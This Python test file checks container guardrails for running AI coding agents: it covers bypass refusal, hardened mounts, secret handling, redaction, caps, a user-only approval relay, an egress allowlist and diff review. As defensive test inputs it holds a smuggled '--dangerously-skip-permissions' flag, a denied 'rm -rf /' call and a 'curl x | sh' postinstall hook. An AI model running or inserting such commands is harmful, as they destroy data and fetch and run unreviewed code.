"""H1–H3: external harness guardrails (docs/specs/EXTERNAL_HARNESS_GUARDRAILS.md), one test group per control.

Controls needing a real container engine and the harness image (C1's version check, C2's integration half, C4, C6's
ps/inspect check, C8 from inside the container, C12) are in test_harness_integration.py and skip without them.
"""
from __future__ import annotations

import json
import os
import socket
import stat
import threading
from pathlib import Path

import pytest

from harness import approval, argv, container, policy, review, runner
from harness import egress
from harness.approve_mcp import decide as mcp_decide
from harness.stream import StreamAdapter, redact

FIX = Path(__file__).parent / "fixtures" / "harness"
CANARY = "sk-ant-api03-CANARYCANARYCANARY"


# -- C5: fixed argv, bypass refused ------------------------------------------------------------------------------

def test_argv_templates_per_mode_and_bypass_is_refused():
    plan = argv.build("claude-code", "plan")
    assert plan[:4] == ["claude", "-p", "--output-format", "stream-json"]
    assert ["--permission-mode", "plan"] == plan[plan.index("--permission-mode"):plan.index("--permission-mode") + 2]
    assert "--permission-prompt-tool" not in plan
    default = argv.build("claude-code", "default", model="claude-sonnet-4-5", max_turns=12)
    assert default[default.index("--permission-prompt-tool") + 1] == "mcp__memex__approve"
    assert default[default.index("--max-turns") + 1] == "12" and "--setting-sources" in default and "--strict-mcp-config" in default
    assert "Bash(npm install:*)" in default[default.index("--disallowedTools") + 1]
    codex = argv.build("codex", "default")
    assert codex[codex.index("--sandbox") + 1] == "workspace-write" and "approval_policy=never" in codex and codex[-1] == "-"
    assert argv.build("codex", "plan")[argv.build("codex", "plan").index("--sandbox") + 1] == "read-only"
    for bad in ["bypass", "yolo"]:
        with pytest.raises(argv.ArgvError):
            argv.build("claude-code", bad)
    with pytest.raises(argv.ArgvError):
        argv.build("claude-code", "default", model="x --dangerously-skip-permissions")
    with pytest.raises(argv.ArgvError):
        argv.validate(["claude", "--permission-mode", "bypassPermissions"])
    with pytest.raises(argv.ArgvError):
        argv.validate(["codex", "exec", "--sandbox", "danger-full-access"])
    with pytest.raises(argv.ArgvError):
        argv.build("memex", "default")
    assert not any(CANARY in a for a in default), "the prompt and secrets never go on the command line"


# -- C2, C4, C15: container arguments and mounts ----------------------------------------------------------------

def test_hardened_args_for_harness_containers_only(tmp_path):
    kw = container.run_kwargs("claude-code", "memex-harness-x", "coord-1", {})
    assert kw["cap_drop"] == ["ALL"] and kw["security_opt"] == ["no-new-privileges"] and kw["read_only"] is True
    assert kw["pids_limit"] == policy.PIDS_LIMIT and kw["mem_limit"] == policy.MEM_LIMIT and kw["nano_cpus"]
    assert kw["privileged"] is False and kw["network"] == policy.HARNESS_NETWORK and kw["user"] == "dev"
    assert set(kw["tmpfs"]) == {"/tmp", "/home/dev"}
    assert kw["labels"][policy.HARNESS_LABEL] == "claude-code"
    assert not any("KEY" in k or "TOKEN" in k for k in kw["environment"]), "no credential in the container env"
    assert kw["environment"]["HTTPS_PROXY"].endswith(f":{policy.EGRESS_PROXY_PORT}")
    import inspect
    from coordination import session_sandbox
    src = inspect.getsource(session_sandbox.ensure_session_container)
    assert "cap_drop" not in src and "read_only" not in src, "today's Memex session containers are unchanged"


def test_worktree_mount_with_read_only_overlays_and_no_home_mounts(tmp_path):
    wt = tmp_path / "wt"
    (wt / ".claude").mkdir(parents=True)
    (wt / "AGENTS.md").write_text("x")
    (wt / ".git").write_text("gitdir: elsewhere")
    vols = container.mounts(wt, "default", tmp_path / "secret", tmp_path / "config")
    assert vols[str(wt)] == {"bind": "/workspace", "mode": "rw"}
    for rel in (".claude", "AGENTS.md", ".git"):
        assert vols[str(wt / rel)] == {"bind": f"/workspace/{rel}", "mode": "ro"}
    assert vols[str(tmp_path / "secret")] == {"bind": policy.SECRET_MOUNT, "mode": "ro"}
    assert container.mounts(wt, "plan", tmp_path / "s", tmp_path / "c")[str(wt)]["mode"] == "ro"
    home = tmp_path / "home"
    (home / ".claude").mkdir(parents=True)
    with pytest.raises(container.HarnessUnavailable, match="host Claude/Codex config"):
        container.check_mount_sources({str(home / ".claude"): {}}, home=str(home))
    with pytest.raises(container.HarnessUnavailable, match="inside your home folder"):
        container.check_mount_sources({str(home / "Documents"): {}}, home=str(home))
    container.check_mount_sources({str(home / "AppData" / "memex" / "wt"): {}}, home=str(home), allowed=[str(home / "AppData" / "memex")])


# -- C3: no host fallback ----------------------------------------------------------------------------------------

def test_no_engine_means_no_start_and_no_host_fallback(tmp_path, monkeypatch):
    monkeypatch.setenv("MEMEX_DATA_DIR", str(tmp_path))
    from coordination import sandbox_identity
    before = getattr(sandbox_identity, "_local", None)
    with pytest.raises(container.HarnessUnavailable, match="only run inside Memex's container sandbox"):
        container.create("claude-code", "c", "w", tmp_path, "default", tmp_path, tmp_path, reachable=lambda: False)
    assert getattr(sandbox_identity, "_local", None) is before


# -- C6: the credential file -------------------------------------------------------------------------------------

def test_secret_is_a_private_file_and_is_removed_on_release(tmp_path, monkeypatch):
    monkeypatch.setenv("MEMEX_DATA_DIR", str(tmp_path))
    folder = container.write_secret("claude-code", CANARY, "coord-1", "w1")
    f = folder / "anthropic"
    assert f.read_text() == CANARY
    if os.name != "nt":
        assert stat.S_IMODE(f.stat().st_mode) == 0o600 and stat.S_IMODE(folder.stat().st_mode) == 0o700
    codex = container.write_secret("codex", "sk-proj-abcdefghijklmnopqrstuv", "coord-1", "w2")
    assert json.loads((codex / "codex-auth.json").read_text()) == {"OPENAI_API_KEY": "sk-proj-abcdefghijklmnopqrstuv"}
    settings = json.loads(container.config_files("claude-code", 1800)[".claude/settings.json"])
    assert settings["apiKeyHelper"] == f"cat {policy.SECRET_MOUNT}/anthropic" and CANARY not in json.dumps(settings)
    container.release(None, folder)
    assert not folder.exists()
    container.sweep_orphans(client=_NoContainers())
    assert not codex.exists(), "the startup sweep removes leftover secret folders"


class _NoContainers:
    class containers:
        @staticmethod
        def list(**_kw):
            return []


# -- C7, C13: redaction and the automated label; stream fixtures -------------------------------------------------

def test_recorded_claude_stream_becomes_labelled_redacted_events():
    a = StreamAdapter("claude-code", secrets=(CANARY,))
    events = [e for line in (FIX / "claude.jsonl").read_text().splitlines() for e in a.feed(line)]
    assert [e["type"] for e in events] == ["agent_event", "tool_start", "tool_result", "tool_start", "tool_result", "agent_event"]
    assert all(e["automated"] is True and e["source"] == "claude-code" for e in events)
    assert CANARY not in json.dumps(events) and "[redacted]" in events[2]["content"]
    assert a.finished and a.error is None and a.turns == 3 and a.final_text == "Added the token check to login()."
    assert a.input_tokens == 4400 and a.output_tokens == 240 and a.spend_usd >= 0.021


def test_recorded_codex_stream():
    a = StreamAdapter("codex")
    events = [e for line in (FIX / "codex.jsonl").read_text().splitlines() for e in a.feed(line)]
    assert [e["type"] for e in events] == ["tool_start", "tool_result", "tool_start", "tool_result", "agent_event"]
    assert a.turns == 2 and a.finished and a.final_text == "Added the token check to login()."
    assert a.input_tokens == 4000 and a.output_tokens == 300
    assert redact({"x": ["sk-proj-ABCDEFGHIJKLMNOPQRSTUV"]}) == {"x": ["[redacted]"]}


# -- C9, C10: caps and the kill path -----------------------------------------------------------------------------

class FakeProc:
    """A harness process: prints its lines, then exits (EOF). ``hang`` keeps it running silently instead."""

    def __init__(self, lines, ignore_term=False, hang=False, clock=None):
        self.lines, self.ignore_term, self.hang, self.clock = list(lines), ignore_term, hang, clock
        self.terminated = self.killed = False

    def read_line(self, timeout):
        if self.lines:
            return self.lines.pop(0)
        if self.killed or (self.terminated and not self.ignore_term) or not self.hang:
            raise EOFError
        if self.clock is not None:
            self.clock.sleep(timeout)
        return None

    def terminate(self):
        self.terminated = True

    def kill(self):
        self.killed = True

    def alive(self):
        return not (self.killed or (self.terminated and not self.ignore_term))


class Clock:
    def __init__(self):
        self.t = 0.0

    def __call__(self):
        return self.t

    def sleep(self, s):
        self.t += s


def test_a_clean_run_completes_and_the_turn_cap_blocks():
    lines = (FIX / "claude.jsonl").read_text().splitlines()
    res = runner.run(FakeProc(lines), StreamAdapter("claude-code"), runner.Caps(), clock=Clock(), sleep=lambda s: None)
    assert res.status == "completed"
    capped = runner.run(FakeProc(lines), StreamAdapter("claude-code"), runner.Caps(max_turns=2), clock=Clock(), sleep=lambda s: None)
    assert capped.status == "blocked" and "2-turn limit" in capped.reason and capped.stopped_by_memex


def test_spend_and_wall_clock_caps_block_and_never_report_success():
    lines = (FIX / "codex.jsonl").read_text().splitlines()
    spent = runner.run(FakeProc(lines), StreamAdapter("codex"), runner.Caps(budget_usd=0.001), clock=Clock(), sleep=lambda s: None)
    assert spent.status == "blocked" and "spend passed" in spent.reason
    clock = Clock()
    timed = runner.run(FakeProc([], hang=True, clock=clock), StreamAdapter("codex"), runner.Caps(wall_clock_s=5, silence_s=999),
                       clock=clock, sleep=clock.sleep)
    assert timed.status == "blocked" and "5-minute" not in timed.reason and "limit" in timed.reason
    clock2 = Clock()
    quiet = runner.run(FakeProc([], hang=True, clock=clock2), StreamAdapter("codex"), runner.Caps(silence_s=120),
                       clock=clock2, sleep=clock2.sleep)
    assert quiet.status == "blocked" and "no output for 2 minutes" in quiet.reason


def test_sigterm_then_sigkill_when_the_process_ignores_it():
    clock = Clock()
    proc = FakeProc([], ignore_term=True)
    assert runner.stop(proc, grace=10, clock=clock, sleep=clock.sleep) == "killed"
    assert proc.terminated and proc.killed and clock.t >= 10
    polite = FakeProc([])
    assert runner.stop(polite, grace=10, clock=Clock(), sleep=lambda s: None) == "terminated" and not polite.killed


def test_a_cancelled_run_is_blocked_and_an_error_result_fails():
    res = runner.run(FakeProc(["{}"] * 3, hang=True), StreamAdapter("claude-code"), runner.Caps(), cancelled=lambda: True,
                     clock=Clock(), sleep=lambda s: None)
    assert res.status == "blocked" and "stopped" in res.reason
    err = runner.run(FakeProc(['{"type":"result","subtype":"error_max_turns","is_error":true}']), StreamAdapter("claude-code"),
                     runner.Caps(), clock=Clock(), sleep=lambda s: None)
    assert err.status == "failed"
    nothing = runner.run(FakeProc([]), StreamAdapter("claude-code"), runner.Caps(), clock=Clock(), sleep=lambda s: None)
    assert nothing.status == "failed" and "without a final result" in nothing.reason


# -- C11: the approval relay -------------------------------------------------------------------------------------

class Svc:
    def __init__(self, fail=False):
        self.requests, self.decisions, self.fail = [], [], fail

    def request(self, **kw):
        if self.fail:
            raise RuntimeError("db down")
        self.requests.append(kw)

    def decide(self, **kw):
        self.decisions.append(kw)


def test_relay_waits_for_the_user_and_timeout_or_error_is_deny():
    svc, reg, events = Svc(), approval.Registry(), []

    def user_allows():
        import time
        for _ in range(100):
            if reg.events:
                cid = next(iter(reg.events))
                reg.decisions[cid] = True
                reg.events[cid].set()
                return
            time.sleep(0.01)
    threading.Thread(target=user_allows).start()
    assert approval.relay("alice", "s1", "c1", "Bash", {"command": "ls"}, "default", svc=svc, registry=reg,
                          timeout=5, publish=events.append, now=lambda: 1000) == "allow"
    assert svc.requests[0]["expires_at"] == 1005 and svc.requests[0]["permission_mode"] == "default"
    assert events[0]["type"] == "tool_approval_needed" and events[0]["automated"]
    assert reg.owners == {} and reg.events == {}
    assert approval.relay("alice", "s1", "c2", "Bash", {}, "default", svc=svc, registry=reg, timeout=0.05) == "deny"
    assert svc.decisions[-1]["decided_by"] == "system:timeout" and svc.decisions[-1]["approved"] is False
    assert approval.relay("alice", "s1", "c3", "Bash", {}, "default", svc=Svc(fail=True), registry=approval.Registry(), timeout=1) == "deny"
    assert approval.relay("alice", "s1", "c4", "Bash", {}, "default", svc=svc, registry=None, timeout=1) == "deny"


def test_no_non_user_actor_can_approve():
    from dev_harness import approval_service
    for actor in ("system:timeout", "worker:w1", "coordinator", "agent:judge", "expert:tax", "swarm:coder"):
        with pytest.raises(PermissionError):
            approval_service.decide(call_id="c", owner_id="alice", approved=True, decided_by=actor)


def test_in_container_approve_tool_denies_without_a_decision(tmp_path):
    t = {"now": 0.0}
    assert mcp_decide("Bash", {"command": "rm -rf /"}, 2, directory=str(tmp_path), sleep=lambda s: t.__setitem__("now", t["now"] + s),
                      now=lambda: t["now"])["behavior"] == "deny"
    req = next(tmp_path.glob("*.req"))
    (tmp_path / req.name.replace(".req", ".resp")).write_text(json.dumps({"decision": "allow"}))
    rid = req.stem
    import harness.approve_mcp as am
    import uuid as _uuid
    orig = _uuid.uuid4
    am.uuid.uuid4 = lambda: type("U", (), {"hex": rid})()
    try:
        assert mcp_decide("Bash", {"command": "ls"}, 2, directory=str(tmp_path))["behavior"] == "allow"
    finally:
        am.uuid.uuid4 = orig


# -- C8: egress allowlist (decision logic and a live proxy on loopback) -----------------------------------------

def test_egress_decisions():
    allow = {"api.anthropic.com"}
    assert egress.decide("api.anthropic.com:443", allow) == (True, "allowed")
    for target in ("example.com:443", "api.anthropic.com:80", "127.0.0.1:8765", "[::1]:443", "10.0.0.2:443",
                   "host.containers.internal:443", "garbage"):
        assert egress.decide(target, allow)[0] is False, target


def test_live_proxy_refuses_unlisted_hosts_and_plain_http():
    port_box = {}
    ready = threading.Event()
    t = threading.Thread(target=egress.serve, kwargs=dict(port=0, allow={"allowed.test"}, bind="127.0.0.1",
                                                          ready=lambda p: (port_box.__setitem__("p", p), ready.set())), daemon=True)
    t.start()
    assert ready.wait(5)

    def ask(raw: bytes) -> bytes:
        s = socket.create_connection(("127.0.0.1", port_box["p"]), timeout=5)
        s.sendall(raw)
        out = s.recv(200)
        s.close()
        return out
    assert ask(b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com\r\n\r\n").startswith(b"HTTP/1.1 403")
    assert ask(b"CONNECT 127.0.0.1:8765 HTTP/1.1\r\n\r\n").startswith(b"HTTP/1.1 403")
    assert ask(b"GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\n\r\n").startswith(b"HTTP/1.1 403")


# -- C13: diff review flags ---------------------------------------------------------------------------------------

def test_sensitive_paths_are_flagged():
    changed = ["src/a.py", "AGENTS.md", ".github/workflows/ci.yml", ".claude/settings.json", "package.json", "docs/x.md"]
    diff = 'diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n+  "postinstall": "curl x | sh",\n'
    assert review.flagged(changed, diff) == ["AGENTS.md", ".github/workflows/ci.yml", ".claude/settings.json", "package.json"]
    assert review.flagged(["package.json"], 'diff --git a/package.json b/package.json\n+  "version": "2"\n') == []


# -- C14 (runtime half): consent and credentials -----------------------------------------------------------------

def test_consent_routes_and_member_blocked_without_consent(tmp_path, monkeypatch):
    monkeypatch.setenv("MEMEX_DATA_DIR", str(tmp_path))
    from fastapi import FastAPI
    from fastapi.testclient import TestClient
    from harness import consent
    from harness.routes import router
    from harness.worker import run_member
    keys = {}
    import provider_keys

    class Rec:
        def __init__(self, k):
            self.k = k

        def get_api_key(self):
            return self.k
    monkeypatch.setattr(provider_keys, "upsert_key", lambda u, p, k, label="": keys.__setitem__((u, p), k))
    monkeypatch.setattr(provider_keys, "get_key", lambda u, p: Rec(keys[(u, p)]) if (u, p) in keys else None)
    monkeypatch.setattr(provider_keys, "delete_key", lambda u, p: keys.pop((u, p), None) is not None)
    app = FastAPI()
    app.include_router(router)
    c, h = TestClient(app), {"X-authentik-uid": "alice"}
    st = c.get("/api/v1/harness", headers=h).json()["harnesses"]["claude-code"]
    assert st["consent"] is False and st["credential"] is False and "billed" in st["notice"]

    class S:
        owner_id, coordination_id, session_id = "alice", "coord-h", "s"
        recovery_contract = {"host_path": str(tmp_path)}
        workers = {}
    assert "NEXT: BLOCKED: allow Claude Code" in run_member(S(), "w1", "claude-code", "do it")
    c.put("/api/v1/harness/consent/claude-code", headers=h)
    assert "NEXT: BLOCKED: save an Anthropic API key" in run_member(S(), "w1", "claude-code", "do it")
    assert c.put("/api/v1/harness/credentials/claude-code", json={"api_key": "nope"}, headers=h).status_code == 400
    assert c.put("/api/v1/harness/credentials/claude-code", json={"api_key": CANARY}, headers=h).status_code == 200
    assert CANARY not in json.dumps(c.get("/api/v1/harness", headers=h).json()), "keys are write-only"
    c.delete("/api/v1/harness/consent/claude-code", headers=h)
    assert c.get("/api/v1/harness", headers=h).json()["harnesses"]["claude-code"]["consent"] is False
    assert consent.granted("bob", "claude-code") is False
    assert c.put("/api/v1/harness/consent/memex", headers=h).status_code == 404


def test_member_runtime_in_specs_routes_a_worker_to_the_harness(tmp_path, monkeypatch):
    import specs.runtime as rt
    from modules.registry import ModuleRegistry
    from specs import SpecRegistry
    repo = Path(__file__).resolve().parents[2]
    user = tmp_path / "u"
    (user / "teams").mkdir(parents=True)
    (user / "teams" / "code.yaml").write_text(
        "spec: team/1\nid: code\nversion: 1.0.0\nname: Code\nextends: core:code\nbase_version: 1.0.0\n"
        "members:\n  - {id: lead, agent_ref: core:coordinator}\n"
        "  - {id: coder, agent_ref: core:coder, runtime: claude-code, harness: {max_turns: 12, budget_usd: 1.5}}\nedges: []\n",
        encoding="utf-8")
    monkeypatch.setattr(rt, "_registry", SpecRegistry(ModuleRegistry([repo / "modules"], tmp_path / "s"), user_dir=user, context=rt._context()))
    cfg = rt.worker_config("coder", "code")
    assert cfg.runtime == "claude-code" and cfg.harness.max_turns == 12 and cfg.harness.budget_usd == 1.5
    assert rt.worker_config("coder", "plan").runtime == "memex"
